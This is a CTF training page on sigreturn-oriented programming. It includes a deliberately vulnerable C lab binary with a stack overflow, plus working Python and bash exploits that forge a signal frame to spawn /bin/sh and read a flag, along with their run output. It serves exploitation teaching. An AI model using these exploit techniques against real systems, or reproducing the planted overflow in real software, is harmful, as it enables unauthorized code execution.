# Sigreturn-oriented programming (SROP)

> **Category:** PWN · ROP · **Difficulty:** Intermediate → Advanced · **Owner:** P3 · **Lab demo:** `solves/s19_srop.py` (verified ✔, see [RESULTS.md](../../scripts/lab/RESULTS.md))
> **Related:** [ROP chains (ret2syscall)](../rop-chains/README.md) · [Stack pivot (leave; ret)](../stack-pivot/README.md) · [seccomp sandboxes and ORW shellcode](../seccomp-orw/README.md)
> **Practice first:** exercise P19 in [EXERCISES.md](../../scripts/lab/EXERCISES.md) (local lab). The worked example below is its solution.

## Overview

- **What:** The `rt_sigreturn` syscall (15) restores all registers from a signal frame on the stack. With `syscall` and a way to set rax = 15, one fake frame sets every register for any syscall.
- **Objective:** Call execve('/bin/sh', 0, 0) (or mprotect, read…) with a forged signal frame.
- **Concepts:** Signal frames, rt_sigreturn, minimal gadgets.
- **Typical difficulty:** Intermediate → Advanced.

## Recognition

- Tiny or hand-written binaries with `syscall` but few pop gadgets.
- A way to set rax = 15 (`pop rax`, or a read() returning 15 bytes).
- Large overflow (a frame is 248 bytes).

## Prerequisites

- Frame fields: rax, rdi, rsi, rdx, rip, rsp …; `SigreturnFrame()` in pwntools knows the layout.
- A known address of `/bin/sh` (in the binary, or written to .bss).

## Tools

| Tool | When / why | Key command |
|---|---|---|
| pwntools `SigreturnFrame` | Build the frame | `f = SigreturnFrame(); f.rax = 59; …` |
| ROPgadget / ropper | List gadgets | `ROPgadget --binary ./chall \| grep 'pop rdi'` |
| pwntools | Drive the menu, pack addresses | `io.sendlineafter(b'> ', b'1')` |

### Scripts and automation

- `challenges/pwn/scripts/pwn_triage.py ./chall` (protections, dangerous calls, win symbols, gadgets, suggested technique)

## Solving workflow

1. Find `syscall` and a way to make rax = 15.
2. Locate or write `/bin/sh`.
3. Chain: set rax=15, syscall, then the frame with rax=59, rdi=binsh, rsi=rdx=0, rip=syscall.
4. Send commands to the shell.

**If that fails:**
- No `/bin/sh` string → first frame calls read() into .bss with rsp pointing at a second chain/frame.
- mprotect frame to make memory executable, then shellcode.

## Worked example (verified in the local lab)

A binary with `pop rax; ret`, `syscall; ret` and a `/bin/sh` string, and a 0x400-byte read into a 32-byte buffer.

Challenge files (`public/19/`): `19_srop.c`, `chall`, `common.h`, `flag.txt`

<!-- BEGIN lab-source src/19_srop.c -->
_Vulnerable code: `challenges/pwn/scripts/lab/src/19_srop.c`_

```c
#include "common.h"
/* Sigreturn-oriented programming: almost no gadgets, but 'syscall; ret' and 'pop rax; ret' exist.
   rt_sigreturn (syscall 15) loads every register from a frame on the stack: set them for execve. */
const char shell[] = "/bin/sh";
void gadgets(void) { __asm__("pop %rax; ret; syscall; ret"); }
void vuln(void) {
    char buf[32];
    puts("Say something:");
    read(0, buf, 0x400);                                                            /* BUG */
}
int main(void) { setup(); vuln(); return 0; }
```
<!-- END lab-source src/19_srop.c -->

<!-- BEGIN demo-code s19 -->
_File: `challenges/pwn/scripts/lab/solves/s19_srop.py`_

```python
"""19 SROP: pop rax = 15 (rt_sigreturn), syscall, and a fake signal frame that sets rax=59 (execve),
rdi="/bin/sh", rsi=rdx=0, rip=syscall."""
from common import chall, start, step, show, done, find_flag, protections, buffer_offset
from pwn import p64, ROP, SigreturnFrame, constants

elf, path, _ = chall("19")
show("protections", protections(elf))
off = buffer_offset(path)
pop_rax = ROP(elf).find_gadget(["pop rax", "ret"])[0]
syscall = next(elf.search(b"\x0f\x05\xc3"))        # syscall; ret
binsh = next(elf.search(b"/bin/sh\x00"))
show("pop rax; ret / syscall; ret / '/bin/sh'", f"{hex(pop_rax)} / {hex(syscall)} / {hex(binsh)}")
frame = SigreturnFrame()
frame.rax, frame.rdi, frame.rsi, frame.rdx, frame.rip = constants.SYS_execve, binsh, 0, 0, syscall
step(f"Payload: {off} bytes padding + pop rax + 15 + syscall + frame ({len(bytes(frame))} bytes)")
_, io = start("19")
io.sendafter(b"something:\n", b"A" * off + p64(pop_rax) + p64(15) + p64(syscall) + bytes(frame))
io.sendline(b"cat flag.txt; exit")
out = io.recvall(timeout=3)
show("shell output", out)
done(find_flag(out))
```
<!-- END demo-code s19 -->

Output of the verified run:

<!-- BEGIN demo-output s19 -->
```text
$ python3 solves/s19_srop.py
protections: arch=amd64 RELRO=Partial canary=False NX=True PIE=False
    disassembly: 4011e8:	lea    rax,[rbp-0x20]  ->  buffer at rbp-0x20
    pop rax; ret / syscall; ret / '/bin/sh': 0x4011c5 / 0x4011c7 / 0x402008
[*] Payload: 40 bytes padding + pop rax + 15 + syscall + frame (304 bytes)
    shell output: b'FLAG{sigreturn_sets_every_register}\n'
[+] FLAG: FLAG{sigreturn_sets_every_register}
```
<!-- END demo-output s19 -->

**Why it works:** sigreturn loads all registers from our frame, so the second `syscall` runs execve with exactly the arguments we chose.

### Kali terminal solution

The same lab challenge solved from a Kali Linux terminal with standard tools (verified: the script below is run by `run_all.py` and must print the flag, see `RESULTS.md`).

<!-- BEGIN demo-kali s19 -->
_File: `challenges/pwn/scripts/lab/solves/s19_srop.sh` (run from `solves/`)_

```bash
#!/usr/bin/env bash
# 19 SROP: ROPgadget finds 'pop rax; ret' and 'syscall' (it lists syscall as a gadget on its own), strings
# finds "/bin/sh"; the signal frame layout has no stock CLI, so pwntools' SigreturnFrame builds it.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
N=19; cd ../public/$N
pr=$(ROPgadget --binary chall --only "pop|ret" | awk '/: pop rax ; ret$/ && !f {print $1; f=1}')
sc=$(ROPgadget --binary chall | awk '/: syscall$/ && !f {print $1; f=1}')
binsh=0x$(strings -a -t x chall | awk '$2=="/bin/sh"{print $1}')
binsh=$(printf '0x%x' $(( binsh + 0x400000 )))     # file offset -> address (no PIE, .rodata mapped 1:1 from 0x400000)
off=$(( $(objdump -d -M intel chall | awk '/<vuln>:/,/^$/' | grep -o 'rbp-0x[0-9a-f]*' | head -1 | cut -d- -f2) + 8 ))
echo "[*] offset $off, pop rax $pr, syscall $sc, /bin/sh $binsh"
python3 -c "import sys; from pwn import SigreturnFrame, p64, context; context.arch='amd64'
f = SigreturnFrame(); f.rax, f.rdi, f.rsi, f.rdx, f.rip = 59, $binsh, 0, 0, $sc
sys.stdout.buffer.write(b'A'*$off + p64($pr) + p64(15) + p64($sc) + bytes(f))" > /tmp/p19.bin
{ cat /tmp/p19.bin; sleep 0.3; echo 'cat flag.txt; exit'; } | ./chall | tee /tmp/o$N
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/o$N | head -1)"
```
<!-- END demo-kali s19 -->

Output of the verified run:

<!-- BEGIN demo-kali-output s19 -->
```text
$ bash solves/s19_srop.sh
[*] offset 40, pop rax 0x00000000004011c5, syscall 0x00000000004011c7, /bin/sh 0x402008
Say something:
FLAG{sigreturn_sets_every_register}
[+] FLAG: FLAG{sigreturn_sets_every_register}
```
<!-- END demo-kali-output s19 -->

## Troubleshooting and advanced approaches

### Common mistakes and dead ends

- Forgetting to set rip to a syscall instruction.
- ROPgadget shows `syscall` as its own gadget (no `; ret`): search for `: syscall$`.

### Advanced techniques and variations

- Chained SROP for read → mprotect → shellcode.
- Setting rax via read()'s return value (send exactly 15 bytes).

## Quick reference

| Clue / situation | First action |
|---|---|
| syscall + pop rax, no other gadgets | SROP |
